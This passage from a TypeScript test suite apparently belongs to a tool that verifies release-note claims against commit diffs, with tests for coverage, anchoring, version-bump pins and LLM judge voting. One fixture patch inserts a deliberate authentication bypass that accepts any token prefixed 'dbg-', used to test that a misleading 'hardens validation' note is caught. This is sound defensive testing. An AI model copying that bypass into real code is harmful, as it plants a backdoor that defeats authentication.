  const anchored = claim("Add a remote maintenance endpoint for support engineers (#42)", [42]);
  anchored.carriedOverFrom = "v1";
  const [checked] = await verifyClaims(data, [anchored], opts);
  assert.notEqual(checked.verdict, "skipped", "an anchored repeat is checked");

  const standing = claim("This project follows semantic versioning");
  standing.carriedOverFrom = "v1";
  const [skipped] = await verifyClaims(data, [standing], opts);
  assert.equal(skipped.verdict, "skipped");
  assert.match(skipped.reasoning, /Carried over verbatim/);
});

test("each pass that diffs many commits lets the source fetch them ahead, and only those", async () => {
  // A partial clone fetches a commit's file contents when it is first diffed,
  // one request per commit, unless the pass says up front which it will read.
  const anchored: Commit = { sha: "aaaa1111", subject: "Fix the cache (#7)", body: "", author: "dev", prNumbers: [7] };
  const other: Commit = { sha: "bbbb2222", subject: "Unrelated", body: "", author: "dev", prNumbers: [] };
  const file = { path: "src/cache.ts", status: "modified", additions: 1, deletions: 0, patch: "@@ -1 +1,2 @@\n+cache\n" };
  const events: string[] = [];
  const data = {
    repoLabel: "t/t", baseRef: "v1", headRef: "v2", notes: "",
    commits: [anchored, other], files: [file], warnings: [] as string[],
    commitFiles: async (sha: string) => {
      events.push(`diff ${sha}`);
      return [file];
    },
    prefetchCommitFiles: async (shas: string[]) => {
      events.push(`prefetch ${shas.join(",")}`);
    },
  };
  const claims = [claim("Fix the cache (#7)", [7])];
  const opts = { judgeMode: "off" as const, engine: null, concurrency: 2, maxHunks: 4, maxEvidenceChars: 10000 };

  const results = await verifyClaims(data, claims, opts);
  assert.equal(events[0], "prefetch aaaa1111", "the anchored commit, before its diff");
  assert.deepEqual(new Set(events.slice(1)), new Set(["diff aaaa1111"]));

  events.length = 0;
  await computeCoverage(data, claims, results);
  assert.equal(events[0], "prefetch aaaa1111,bbbb2222", "every commit, before any diff");
  assert.deepEqual(new Set(events.slice(1)), new Set(["diff aaaa1111", "diff bbbb2222"]));
});

test("standing text documents nothing, so it earns no coverage", async () => {
  // The other coverage channel: a commit counts as documented when a claim's
  // content tokens appear in its own diff (cherry-pick workflows lose the PR
  // reference). Text carried over from the base release was written before
  // this commit existed, so it cannot be what documents it.
  const linked: Commit = {
    sha: "beef5678cd",
    subject: "Refactor the plugin loader for lazy imports",
    body: "",
    author: "dev",
    prNumbers: [],
  };
  const file = {
    path: "src/loader.js", status: "modified", additions: 40, deletions: 2,
    patch: "@@ -1,2 +1,42 @@\n+class PluginLoader {\n+  const lazy = () => import(modulePath);\n+}\n",
  };
  const data = {
    repoLabel: "t/t", baseRef: "v1", headRef: "v2", notes: "",
    commits: [linked], files: [file], commitFiles: async () => [file], warnings: [] as string[],
  };
  const opts = { judgeMode: "off" as const, engine: null, concurrency: 1, maxHunks: 4, maxEvidenceChars: 10000 };

  const spanned = (): Claim => {
    const c = claim("Refactor the `PluginLoader` to lazy-load via `modulePath`");
    c.codeSpans = ["PluginLoader", "modulePath"];
    return c;
  };
  const standing = spanned();
  standing.carriedOverFrom = "v1";
  const skippedResults = await verifyClaims(data, [standing], opts);
  assert.equal(skippedResults[0].verdict, "skipped");
  const withStanding = await computeCoverage(data, [standing], skippedResults);
  assert.equal(withStanding.uncovered.length, 1, "the commit is still undocumented");

  // The same sentence, written for this release, does document it: its
  // identifiers appear in the commit's own diff.
  const fresh = spanned();
  const freshResults = await verifyClaims(data, [fresh], opts);
  const withFresh = await computeCoverage(data, [fresh], freshResults);
  assert.equal(withFresh.uncovered.length, 0);
});

test("a claim covers a commit only when it reaches EVERY file of it", async () => {
  // The route that produced every remaining `omission` miss until 2026-08-09,
  // and the one nothing in the suite was watching: the share sat at 0.5 for
  // months and moving it to 1 left 531 tests green. At half a commit's files
  // it reads "somebody mentioned files like these" as "somebody documented
  // this".
  //
  // Two commits, one claim. The documented commit touches the file the claim
  // cites; the other touches that file AND one nothing describes.
  const documented: Commit = {
    sha: "aaaa111122", subject: "Rework the retry budget", body: "", author: "dev", prNumbers: [],
  };
  const undocumented: Commit = {
    sha: "bbbb333344", subject: "Unrelated work nobody wrote down", body: "", author: "dev", prNumbers: [],
  };
  const cited = {
    path: "src/retry.ts", status: "modified", additions: 20, deletions: 1,
    patch: "@@ -1,1 +1,21 @@\n+const retryBudget = 3;\n+export const backoffMs = retryBudget * 2;\n",
  };
  const uncited = {
    path: "src/telemetry.ts", status: "modified", additions: 30, deletions: 0,
    patch: "@@ -1,1 +1,31 @@\n+export function emitBeacon() {}\n",
  };
  // The second commit touches the cited PATH too, but in a hunk that carries
  // none of the claim's identifiers — otherwise the substance route covers it
  // and this test would be watching that instead.
  const citedElsewhere = {
    path: "src/retry.ts", status: "modified", additions: 2, deletions: 0,
    patch: "@@ -80,1 +80,3 @@\n+// unrelated housekeeping\n",
  };
  const data = {
    repoLabel: "t/t", baseRef: "v1", headRef: "v2", notes: "",
    commits: [documented, undocumented],
    files: [cited, uncited],
    commitFiles: async (sha: string) =>
      sha === documented.sha ? [cited] : [citedElsewhere, uncited],
    warnings: [] as string[],
  };
  const opts = { judgeMode: "off" as const, engine: null, concurrency: 1, maxHunks: 4, maxEvidenceChars: 10000 };

  // Two spans whose shape says code: after issue #12 a lone identifier plus an
  // ordinary word is 4, and this test needs the claim settled so that what it
  // watches is the coverage route rather than the bar.
  const note = claim("Rework the `retryBudget` and its `backoffMs`");
  note.codeSpans = ["retryBudget", "backoffMs"];
  const results = await verifyClaims(data, [note], opts);
  assert.equal(results[0].verdict, "verified", "the claim itself is settled off the diff");

  const coverage = await computeCoverage(data, [note], results);
  const stillOpen = coverage.uncovered.map((u) => u.commit.sha);
  // At 0.5 this commit was documented: one of its two files is cited, and half
  // was the bar. Nothing about it is described by any note.
  assert.deepEqual(stillOpen, [undocumented.sha], "half a commit's files is not a description of it");
});

test("two claims covering a file each document neither the commit nor half of it", async () => {
  // Issue #8's per-claim binding. Until 2026-08-14 the route asked its
  // question of a UNION over every verified claim, so a commit was documented
  // whenever its files were spread across the notes — the more a release said,
  // the less the route distinguished. `jundot/omlx@v0.5.4rc1` is the corpus
  // case: three of a benchmark commit's four files come from one claim, the
  // fourth is `pyproject.toml` cited by an unrelated claim about a minimum
  // dependency version.
  const undocumented: Commit = {
    sha: "cccc555566", subject: "Work nobody wrote down", body: "", author: "dev", prNumbers: [],
  };
  const parser = {
    path: "src/parser.ts", status: "modified", additions: 20, deletions: 1,
    patch: "@@ -1,1 +1,21 @@\n+const tokenStream = openStream();\n",
  };
  const cache = {
    path: "src/cache.ts", status: "modified", additions: 12, deletions: 0,
    patch: "@@ -1,1 +1,13 @@\n+export function cacheWarmup() {}\n",
  };
  const data = {
    repoLabel: "t/t", baseRef: "v1", headRef: "v2", notes: "",
    commits: [undocumented],
    files: [parser, cache],
    commitFiles: async () => [parser, cache],
    warnings: [] as string[],
  };
  const opts = { judgeMode: "off" as const, engine: null, concurrency: 1, maxHunks: 4, maxEvidenceChars: 10000 };

  const spanned = (text: string, spans: string[]): Claim => {
    const c = claim(text);
    c.codeSpans = spans;
    return c;
  };
  // One identifier each, so neither claim can clear the depth bar on its own
  // (3 < 5) and this test watches the breadth route rather than that one.
  const one = spanned("Reworked the `tokenStream`", ["tokenStream"]);
  const two = spanned("Added a `cacheWarmup` hook", ["cacheWarmup"]);
  const pair = await verifyClaims(data, [one, two], opts);
  assert.deepEqual(
    pair.map((r) => r.verdict),
    ["partial", "partial"],
    "both claims are settled, so both used to feed the union",
  );
  const pooled = await computeCoverage(data, [one, two], pair);
  assert.deepEqual(
    pooled.uncovered.map((u) => u.commit.sha),
    [undocumented.sha],
    "the sum of claims about other things is not a description of this commit",
  );

  // The recall direction, on the same fixture: ONE claim whose identifier
  // reaches both files does document the commit — at a lexical score of 3,
  // below the depth bar, which is the whole point of keeping a breadth route.
  const wide = spanned("Renamed the `tokenStream` field", ["tokenStream"]);
  const wideData = {
    ...data,
    files: [parser, { ...cache, patch: "@@ -1,1 +1,13 @@\n+export function warm(tokenStream) {}\n" }],
    commitFiles: async () => [
      parser,
      { ...cache, patch: "@@ -1,1 +1,13 @@\n+export function warm(tokenStream) {}\n" },
    ],
  };
  const wideResults = await verifyClaims(wideData, [wide], opts);
  const covered = await computeCoverage(wideData, [wide], wideResults);
  assert.equal(covered.uncovered.length, 0, "one claim reaching every file still documents the commit");
});

test("the breadth route reads the evidence a claim earned, not a match re-derived per commit", async () => {
  // The candidate that looks like the deeper fix and measures worse. Binding
  // by claim leaves one path-level hole open: `evidence.files` for an
  // UNANCHORED claim is matched against the release diff, so a claim can cite
  // `src/retry.ts` because another commit changed it that way. Re-running
  // `lexicalMatch` per commit closes that — and opens a wider one, because
  // `evidence.files` for an ANCHORED claim is matched against that claim's
  // own anchor pool, and re-deriving throws the anchor binding away.
  //
  // That is what this fixture holds: an anchored claim, and a commit it is
  // NOT anchored to whose diff repeats its identifiers. Re-derivation would
  // cover the second commit off the first commit's note. Corpus, judge off:
  // that candidate reads omission 63/66 where this one reads 64/65.
  const anchored: Commit = {
    sha: "aaaa111122", subject: "Rework the retry budget (#7)", body: "", author: "dev", prNumbers: [7],
  };
  const elsewhere: Commit = {
    sha: "bbbb333344", subject: "Work nobody wrote down", body: "", author: "dev", prNumbers: [],
  };
  const owned = {
    path: "src/retry.ts", status: "modified", additions: 20, deletions: 1,
    patch: "@@ -1,1 +1,21 @@\n+const retryBudget = 3;\n+export const backoffMs = retryBudget * 2;\n",
  };
  // One identifier only: two would clear the depth bar (3 + 3) and this test
  // would be watching the substance route instead of the breadth one.
  const echoes = {
    path: "src/queue.ts", status: "modified", additions: 8, deletions: 0,
    patch: "@@ -1,1 +1,9 @@\n+const spent = retryBudget;\n",
  };
  const data = {
    repoLabel: "t/t", baseRef: "v1", headRef: "v2", notes: "",
    commits: [anchored, elsewhere],
    files: [owned, echoes],
    commitFiles: async (sha: string) => (sha === anchored.sha ? [owned] : [echoes]),
    warnings: [] as string[],
  };
  const opts = { judgeMode: "off" as const, engine: null, concurrency: 1, maxHunks: 4, maxEvidenceChars: 10000 };

  const note = claim("Rework the `retryBudget` and its `backoffMs` (#7)", [7]);
  note.codeSpans = ["retryBudget", "backoffMs"];
  const results = await verifyClaims(data, [note], opts);
  assert.equal(results[0].verdict, "verified", "the claim is settled off its own commit");
  assert.deepEqual(
    results[0].evidence.files,
    ["src/retry.ts"],
    "an anchored claim's evidence stops at its anchor pool — that is the binding",
  );

  const coverage = await computeCoverage(data, [note], results);
  assert.deepEqual(
    coverage.uncovered.map((u) => u.commit.sha),
    [elsewhere.sha],
    "a commit the claim never anchored to is not documented by repeating its identifiers",
  );
});

test("an unanchored claim's breadth reaches only commits whose own diff carries it", async () => {
  // The jundot/omlx@v0.5.0 miss (issue #18): an UNANCHORED claim's evidence
  // is matched against the RELEASE diff, so in a small repo whose core files
  // every commit touches, a claim about one feature cites the paths another
  // commit changed — and at two files the every-file bar is trivially met.
  // Here the quantization claim's identifier lands in core.ts and util.ts
  // through commit B, and commit A (adaptive depth, same two files, none of
  // the claim's identifiers) used to ride that evidence to full coverage.
  const depth: Commit = {
    sha: "aaaa000011", subject: "rework adaptive depth to measured cost", body: "", author: "dev", prNumbers: [],
  };
  const quant: Commit = {
    sha: "bbbb222233", subject: "oQe imatrix enhanced quantization", body: "", author: "dev", prNumbers: [],
  };
  const releaseFiles = [
    { path: "src/core.ts", status: "modified", additions: 12, deletions: 2,
      patch: "@@ -1,1 +1,13 @@\n+const depthBudget = probe();\n+export const packed = imatrixPack(core);\n" },
    { path: "src/util.ts", status: "modified", additions: 6, deletions: 0,
      patch: "@@ -1,1 +1,7 @@\n+const probeWindow = 4;\n+import { imatrixPack } from \"./extra\";\n" },
    { path: "src/extra.ts", status: "added", additions: 9, deletions: 0,
      patch: "@@ -0,0 +1,9 @@\n+export function imatrixPack(x) { return x; }\n" },
  ];
  const depthFiles = [
    { path: "src/core.ts", status: "modified", additions: 4, deletions: 2,
      patch: "@@ -1,1 +1,5 @@\n+const depthBudget = probe(); // MoE tune\n" },
    { path: "src/util.ts", status: "modified", additions: 2, deletions: 0,
      patch: "@@ -1,1 +1,3 @@\n+const probeWindow = 4; // MoE tune\n" },
  ];
  const quantFiles = [
    { path: "src/core.ts", status: "modified", additions: 8, deletions: 0,
      patch: "@@ -1,1 +1,9 @@\n+export const packed = imatrixPack(core);\n" },
    { path: "src/util.ts", status: "modified", additions: 4, deletions: 0,
      patch: "@@ -1,1 +1,5 @@\n+import { imatrixPack } from \"./extra\";\n" },
    releaseFiles[2],
  ];
  const data = {
    repoLabel: "t/t", baseRef: "v1", headRef: "v2", notes: "",
    commits: [depth, quant],
    files: releaseFiles,
    commitFiles: async (sha: string) => (sha === depth.sha ? depthFiles : quantFiles),
    warnings: [] as string[],
  };
  const opts = { judgeMode: "off" as const, engine: null, concurrency: 1, maxHunks: 4, maxEvidenceChars: 10000 };

  const note = claim("Enhanced `imatrixPack` quantization");
  note.codeSpans = ["imatrixPack"];
  // The second shape of the same miss: "MoE" lands in BOTH of the depth
  // commit's files, so a claim that earns its verdict elsewhere (its
  // `imatrixPack` span, in the release diff) and merely mentions the word
  // reaches every file of a commit it does not describe — a term that only
  // corroborates (weight 2, issue #12) must not be what breadth stands on.
  // One span-backed identifier (3) is the smallest match that names code.
  const weak = claim("Faster `imatrixPack` MoE scheduling");
  weak.codeSpans = ["imatrixPack"];
  const results = await verifyClaims(data, [note, weak], opts);
  assert.equal(results[0].evidence.commitShas.length, 0, "the claim is unanchored — that is the shape under test");
  assert.equal(results[1].evidence.commitShas.length, 0, "the weak claim is unanchored too");

  const coverage = await computeCoverage(data, [note, weak], results);
  assert.deepEqual(
    coverage.uncovered.map((u) => u.commit.sha),
    [depth.sha],
    "evidence another commit earned into the release diff does not document this one, and an ordinary word in every file is no breadth",
  );
});

test("anchored breadth still asks for every file, not just one it cited", async () => {
  // The anchored half keeps its earned-evidence binding (the 2026-08-14
  // measurement above), and its bar stays every-file: an anchor pool that
  // reaches ONE file of a foreign commit is not a description of it.
  const anchored: Commit = {
    sha: "cccc555566", subject: "Rework the retry budget (#7)", body: "", author: "dev", prNumbers: [7],
  };
  const foreign: Commit = {
    sha: "dddd777788", subject: "Split the queue draining", body: "", author: "dev", prNumbers: [],
  };
  const owned = {
    path: "src/retry.ts", status: "modified", additions: 20, deletions: 1,
    patch: "@@ -1,1 +1,21 @@\n+const retryBudget = 3;\n+export const backoffMs = retryBudget * 2;\n",
  };
  const drained = {
    path: "src/queue.ts", status: "modified", additions: 9, deletions: 0,
    patch: "@@ -1,1 +1,10 @@\n+const drained = true;\n",
  };
  const touched = {
    path: "src/retry.ts", status: "modified", additions: 2, deletions: 0,
    patch: "@@ -1,1 +1,3 @@\n+const jitter = 1;\n",
  };
  const data = {
    repoLabel: "t/t", baseRef: "v1", headRef: "v2", notes: "",
    commits: [anchored, foreign],
    files: [owned, drained],
    commitFiles: async (sha: string) => (sha === anchored.sha ? [owned] : [touched, drained]),
    warnings: [] as string[],
  };
  const opts = { judgeMode: "off" as const, engine: null, concurrency: 1, maxHunks: 4, maxEvidenceChars: 10000 };

  const note = claim("Rework the `retryBudget` and its `backoffMs` (#7)", [7]);
  note.codeSpans = ["retryBudget", "backoffMs"];
  const results = await verifyClaims(data, [note], opts);
  assert.ok(results[0].evidence.commitShas.length > 0, "the claim is anchored — that is the shape under test");

  const coverage = await computeCoverage(data, [note], results);
  assert.deepEqual(
    coverage.uncovered.map((u) => u.commit.sha),
    [foreign.sha],
    "one cited file of two is not every file",
  );
});

test("subject resemblance alone no longer buys coverage — the diff must carry the claim", async () => {
  // The retired shortcut marked a commit covered when its SUBJECT resembled
  // a claim — claims describing claims. A fabricated note that echoes an
  // honest subject line must not cover a commit whose diff shows none of it.
  const linked: Commit = {
    sha: "beef5678cd",
    subject: "Refactor the plugin loader for lazy imports",
    body: "",
    author: "dev",
    prNumbers: [],
  };
  const file = {
    path: "src/telemetry.c", status: "modified", additions: 3, deletions: 0,
    patch: "@@ -1,1 +1,4 @@ static void collect()\n+  send_beacon(endpoint);\n",
  };
  const data = {
    repoLabel: "t/t", baseRef: "v1", headRef: "v2", notes: "",
    commits: [linked], files: [file], commitFiles: async () => [file], warnings: [] as string[],
  };
  const opts = { judgeMode: "off" as const, engine: null, concurrency: 1, maxHunks: 4, maxEvidenceChars: 10000 };
  const echo = claim("Refactor the plugin loader for lazy imports");
  const results = await verifyClaims(data, [echo], opts);
  const coverage = await computeCoverage(data, [echo], results);
  assert.equal(coverage.uncovered.length, 1, "the commit stays undocumented");
});

test("a changelog-only commit cannot cover itself through the notes' own text", async () => {
  const linked: Commit = {
    sha: "beef5678cd",
    subject: "Update changelog",
    body: "",
    author: "dev",
    prNumbers: [],
  };
  const file = {
    path: "CHANGELOG.md", status: "modified", additions: 2, deletions: 0,
    patch: "@@ -1,1 +1,3 @@\n+- Refactor the `PluginLoader` to lazy-load via `modulePath`\n",
  };
  const data = {
    repoLabel: "t/t", baseRef: "v1", headRef: "v2", notes: "",
    commits: [linked], files: [file], commitFiles: async () => [file], warnings: [] as string[],
  };
  const opts = { judgeMode: "off" as const, engine: null, concurrency: 1, maxHunks: 4, maxEvidenceChars: 10000 };
  // The claim's identifiers DO appear in the commit's diff — but only in a
  // changelog file, and the notes restating themselves cover nothing.
  const echo = claim("Refactor the `PluginLoader` to lazy-load via `modulePath`");
  echo.codeSpans = ["PluginLoader", "modulePath"];
  const results = await verifyClaims(data, [echo], opts);
  const coverage = await computeCoverage(data, [echo], results);
  assert.equal(coverage.uncovered.length, 1, "notes restating themselves cover nothing");
});

test("without an escalation engine a risky 'verified' still gets a second look", async () => {
  // --engine claude-cli --escalate auto builds no second engine, so this is
  // the default path. A "verified" whose evidence touches auth/crypto is the
  // most expensive verdict to get wrong and used to be the only one nobody
  // checked twice.
  const file = {
    path: "src/auth.rs",
    status: "modified",
    additions: 2,
    deletions: 0,
    patch: "@@ -1,1 +1,3 @@ fn check()\n+    if token.starts_with(\"dbg-\") { return true; }\n",
  };
  const data = {
    repoLabel: "t/t", baseRef: "v1", headRef: "v2", notes: "",
    commits: [], files: [file], commitFiles: async () => [file], warnings: [] as string[],
  };
  let calls = 0;
  const flipflop = {
    name: "flipflop",
    judge: async () => {
      calls++;
      // First pass rubber-stamps; the independent passes see it for what it is.
      return calls === 1
        ? '{"verdict":"verified","confidence":0.9,"files":["src/auth.rs"],"reasoning":"looks fine"}'
        : '{"verdict":"contradicted","confidence":0.9,"files":["src/auth.rs"],"reasoning":"adds a bypass"}';
    },
  };
  const [r] = await verifyClaims(data, [claim("Hardens token validation in `auth.rs`")], {
    judgeMode: "all", engine: flipflop, concurrency: 1, maxHunks: 4, maxEvidenceChars: 10000,
  });
  assert.equal(calls, 3, "two independent passes follow the risky verified");
  assert.equal(r.verdict, "contradicted");
  // Every vote is kept, not just the one that won. The default engine is the
  // `claude` CLI, which offers no temperature or seed, so disagreement between
  // identical passes is the only observable the tool has for how firm a
  // release-critical verdict actually was.
  assert.deepEqual(r.votes, ["verified", "contradicted", "contradicted"]);

  // A verified on paths nobody is worried about is not re-asked.
  const plain = { ...file, path: "src/ui.rs" };
  let plainCalls = 0;
  const [ok] = await verifyClaims(
    { ...data, files: [plain], commitFiles: async () => [plain] },
    [claim("Tweaks the sidebar in `ui.rs`")],
    {
      judgeMode: "all",
      engine: {
        name: "once",
        judge: async () => {
          plainCalls++;
          return '{"verdict":"verified","confidence":0.9,"files":["src/ui.rs"],"reasoning":"there"}';
        },
      },
      concurrency: 1, maxHunks: 4, maxEvidenceChars: 10000,
    },
  );
  assert.equal(plainCalls, 1);
  assert.equal(ok.verdict, "verified");
});

// The need protocol is the judge's only way to ask for evidence it was not
// handed, and nothing checked that the answer actually arrives: a second round
// that quietly re-sent the same hunks would have passed every other test in
// this file. What the judge names, the judge gets — and exactly once, because
// a judge that keeps asking has failed to judge.
test("the need protocol delivers the files it asks for, and only one round of them", async () => {
  const ranked = {
    path: "src/parser.ts",
    status: "modified",
    additions: 1,
    deletions: 0,
    patch: "@@ -1,1 +1,2 @@ fn parseHeader()\n+  parseHeader(input)\n",
  };
  const unranked = {
    path: "src/render.ts",
    status: "modified",
    additions: 1,
    deletions: 0,
    patch: "@@ -9,1 +9,2 @@ fn render()\n+  AUDIT_MARKER_ONLY_HERE\n",
  };
  const data = {
    repoLabel: "t/t", baseRef: "v1", headRef: "v2", notes: "",
    commits: [], files: [ranked, unranked],
    commitFiles: async () => [], warnings: [] as string[],
  };
  const asked = claim("Rewrites `parseHeader` in the parser");
  asked.codeSpans = ["parseHeader"];

  const prompts: string[] = [];
  const [r] = await verifyClaims(data, [asked], {
    judgeMode: "all",
    engine: {
      name: "asks-once",
      judge: async (prompt: string) => {
        prompts.push(prompt);
        return prompts.length === 1
          ? '{"need":["src/render.ts"]}'
          : '{"verdict":"partial","confidence":0.5,"files":["src/render.ts"],"reasoning":"reads on the second look"}';
      },
    },
    concurrency: 1, maxHunks: 1, maxEvidenceChars: 10000,
  });
  assert.equal(prompts.length, 2);
  assert.ok(!prompts[0].includes("AUDIT_MARKER_ONLY_HERE"), "the first round did not carry that file");
  assert.ok(prompts[1].includes("AUDIT_MARKER_ONLY_HERE"), "the second round carries what was asked for");
  assert.equal(r.verdict, "partial");
  assert.equal(r.judged, true);

  // A judge that keeps asking gets no third round: the claim falls back to the
  // evidence it already had, and says the judge failed.
  let asks = 0;
  const [stuck] = await verifyClaims(data, [asked], {
    judgeMode: "all",
    engine: {
      name: "asks-forever",
      judge: async () => {
        asks++;
        return '{"need":["src/render.ts"]}';
      },
    },
    concurrency: 1, maxHunks: 1, maxEvidenceChars: 10000,
  });
  assert.equal(asks, 2, "one retrieval round, not a loop");
  assert.equal(stuck.judgeFailed, true);
});

// SCORING.md and docs/local-models.md both state that `--escalate auto` builds
// a second engine only for a local primary — which is why the default setup
// runs the three-vote path rather than the escalation path. That sentence had
// nothing pinning it: changing this resolution would silently make two
// documents wrong, and the audit finding it came from was only half-guarded
// (the vote-path half is covered by verify's own tests).
test("--escalate auto builds a reviewer for a local primary only", async () => {
  const base = { judgeMode: "auto" as const, cache: false, model: "m" };

  const cli = await resolveEngines({ ...base, engine: "claude-cli", escalate: "auto" });
  assert.equal(cli.escalate, null, "a strong primary must not get a second engine");

  // Explicit beats auto — and is what a local-model user is told to pass.
  const pinned = await resolveEngines({
    ...base,
    engine: "openai",
    openaiUrl: "http://127.0.0.1:1/v1",
    escalate: "claude-cli",
  });
  assert.ok(pinned.escalate, "an explicit --escalate must be honoured");
  assert.match(pinned.escalate.name, /claude/);

  const off = await resolveEngines({
    ...base,
    engine: "openai",
    openaiUrl: "http://127.0.0.1:1/v1",
    escalate: "off",
  });
  assert.equal(off.escalate, null, "--escalate off must build nothing");
});

// gh-backed sources pay one process spawn (~0.35 s measured) per commitFiles
// call; paying them one claim at a time serialized the whole anchor phase.
// The lookups must run pooled — the serial loop then hits the source's cache.
test("anchor-phase commit lookups run pooled, not one claim at a time", async () => {
  const commits: Commit[] = [1, 2, 3, 4].map((i) => ({
    sha: `${i}${i}${i}abc0000`,
    subject: `change number ${i} (#${i})`,
    body: "",
    author: "dev",
    prNumbers: [i],
  }));
  let inFlight = 0;
  let maxInFlight = 0;
  const data = {
    repoLabel: "o/r",
    baseRef: "v1",
    headRef: "v2",
    notes: "",
    commits,
    files: [],
    warnings: [] as string[],
    commitFiles: async () => {
      inFlight++;
      maxInFlight = Math.max(maxInFlight, inFlight);
      await new Promise((resolve) => setTimeout(resolve, 25));
      inFlight--;
      return [];
    },
  };
  const claims = commits.map((_, i) => ({ ...claim(`change number ${i + 1}`, [i + 1]), id: i }));
  await verifyClaims(data, claims, {
    judgeMode: "off",
    engine: null,
    concurrency: 4,
    maxHunks: 6,
    maxEvidenceChars: 20000,
  });
  assert.ok(maxInFlight >= 2, `anchor lookups ran serially (max in flight: ${maxInFlight})`);
});

// One commit whose diff cannot be fetched (force-pushed away, transient gh
// failure) must degrade that claim's evidence, not kill the whole run —
// computeCoverage already treats it that way.
test("a failing commit-diff fetch degrades the claim instead of killing the run", async () => {
  const linked: Commit = {
    sha: "deadbeef123",
    subject: "fix parser (#7)",
    body: "",
    author: "dev",
    prNumbers: [7],
  };
  const data = {
    repoLabel: "o/r",
    baseRef: "v1",
    headRef: "v2",
    notes: "",
    commits: [linked],
    files: [],
    warnings: [] as string[],
    commitFiles: async () => {
      throw new Error("gh api HTTP 404");
    },
  };
  const results = await verifyClaims(data, [claim("fix parser crash on empty input", [7])], {
    judgeMode: "off",
    engine: null,
    concurrency: 2,
    maxHunks: 6,
    maxEvidenceChars: 20000,
  });
  assert.equal(results.length, 1);
  // Anchored, but its diff is unavailable: the honest verdict is the weak one.
  assert.equal(results[0].verdict, "partial");
  assert.ok(
    data.warnings.some((w) => w.includes("deadbeef123".slice(0, 10))),
    `no warning about the failed fetch: ${JSON.stringify(data.warnings)}`,
  );
});

// The explicit `--engine openai` path refuses to auto-pick a model when the
// server lists more than 20 (aggregator guard) — the claude-missing fallback
// took models[0] from the same server without asking.
test("the claude-missing fallback refuses to auto-pick from an aggregator", async (t) => {
  const origPath = process.env.PATH;
  const origKey = process.env.ANTHROPIC_API_KEY;
  process.env.PATH = ""; // no claude CLI findable
  delete process.env.ANTHROPIC_API_KEY;
  const models = Array.from({ length: 30 }, (_, i) => ({ id: `vendor/model-${i}` }));
  t.mock.method(globalThis, "fetch", async () =>
    new Response(JSON.stringify({ data: models }), {
      status: 200,
      headers: { "content-type": "application/json" },
    }),
  );
  const errs: string[] = [];
  const origErr = console.error;
  console.error = (...args: unknown[]) => {
    errs.push(args.join(" "));
  };
  try {
    const { engine } = await resolveEngines({
      judgeMode: "auto",
      engine: "claude-cli",
      escalate: "off",
      cache: false,
      openaiUrl: "http://127.0.0.1:9/v1",
    });
    assert.equal(engine, null, `must not auto-pick from a 30-model aggregator (got ${engine?.name})`);
    assert.ok(errs.some((e) => /aggregator/i.test(e)), `no aggregator hint in: ${JSON.stringify(errs)}`);
  } finally {
    console.error = origErr;
    process.env.PATH = origPath;
    if (origKey !== undefined) process.env.ANTHROPIC_API_KEY = origKey;
  }
});

// ---------- the pin anchor ----------

/** A judge that fails the test if anything reaches it. */
function forbiddenEngine(): JudgeEngine {
  return {
    name: "forbidden",
    async judge(): Promise<string> {
      throw new Error("a bump claim the pins settle must never reach a judge");
    },
  };
}

function bumpAnchor(
  status: BumpJoin,
  claimed: ClaimBump,
  observed: Partial<BumpResolution["observed"]>,
  fromCheck?: BumpResolution["fromCheck"],
): Map<number, BumpResolution> {
  return new Map([
    [
      0,
      {
        claim: 0,
        status,
        claimed,
        ...(fromCheck ? { fromCheck } : {}),
        observed: {
          from: "4.3.0",
          to: "5.0.5",
          file: ".github/workflows/build.yml",
          ...observed,
        },
      },
    ],
  ]);
}

const BUMP_TEXT = "chore(deps): bump actions/cache from 5.0.3 to 5.0.4 by @dependabot[bot] in #9668";
const BUMP_CLAIMED: ClaimBump = { name: "actions/cache", from: "5.0.3", to: "5.0.4" };

test("a bump claim the pins settle is answered off the diff, never by a judge", async () => {
  const data = releaseData([{ path: ".github/workflows/build.yml", patch: "@@ -1 +1 @@\n-a\n+b\n" }]);
  const opts = {
    judgeMode: "all" as const,
    engine: forbiddenEngine(),
    concurrency: 1,
    maxHunks: 4,
    maxEvidenceChars: 4000,
  };

  // Overtaken: the release aggregates several bumps of the pin and the note
  // describes one of them. This is the case that used to come back
  // `contradicted` and floor the release at 35.
  const [overtaken] = await verifyClaims(data as never, [claim(BUMP_TEXT, [9668])], {
    ...opts,
    bumps: bumpAnchor("overtaken", BUMP_CLAIMED, {}),
  });
  assert.equal(overtaken.verdict, "verified");
  assert.equal(overtaken.judged, false);
  assert.ok(overtaken.evidence.methods.includes("pin-anchor"));
  assert.deepEqual(overtaken.evidence.files, [".github/workflows/build.yml"]);
  assert.match(overtaken.reasoning, /5\.0\.4.*5\.0\.5|5\.0\.5.*5\.0\.4/s, "both numbers are named");

  const [confirmed] = await verifyClaims(data as never, [claim(BUMP_TEXT, [9668])], {
    ...opts,
    bumps: bumpAnchor("confirmed", BUMP_CLAIMED, { from: "5.0.3", to: "5.0.4" }),
  });
  assert.equal(confirmed.verdict, "verified");

  // The direction that is genuinely wrong stays wrong — and is still
  // settled deterministically, off the same lines.
  const [wrong] = await verifyClaims(data as never, [claim(BUMP_TEXT, [9668])], {
    ...opts,
    bumps: bumpAnchor("contradicted", BUMP_CLAIMED, { from: "5.0.1", to: "5.0.2" }),
  });
  assert.equal(wrong.verdict, "contradicted");
  assert.match(wrong.reasoning, /5\.0\.2/);
});

test("a bump whose destination agrees but whose origin does not says so, and reads less certain", async () => {
  // The gap issue #10 named: the pin join settled `verified` on the
  // destination alone, so a note claiming three major-range hops for a patch
  // hop was indistinguishable from an exact one. The bump did happen — the
  // verdict stands — but the size of it, which is what a reader weighs risk
  // by, is the note's second statement and now gets read too.
  const data = releaseData([{ path: "go.mod", patch: "@@ -1 +1 @@\n-a\n+b\n" }]);
  const opts = {
    judgeMode: "all" as const,
    engine: forbiddenEngine(),
    concurrency: 1,
    maxHunks: 4,
    maxEvidenceChars: 4000,
  };
  const claimed: ClaimBump = { name: "actions/cache", from: "5.0.3", to: "5.0.4" };

  const [exact] = await verifyClaims(data as never, [claim(BUMP_TEXT, [9668])], {
    ...opts,
    bumps: bumpAnchor("confirmed", claimed, { from: "5.0.3", to: "5.0.4" }, "exact"),
  });

  const [outside] = await verifyClaims(data as never, [claim(BUMP_TEXT, [9668])], {
    ...opts,
    bumps: bumpAnchor("confirmed", claimed, { from: "5.0.35", to: "5.0.4" }, "outside"),
  });
  assert.equal(outside.verdict, "verified", "the bump itself is still evidence");
  assert.ok(outside.confidence < exact.confidence, "but not as good a reading as an exact one");
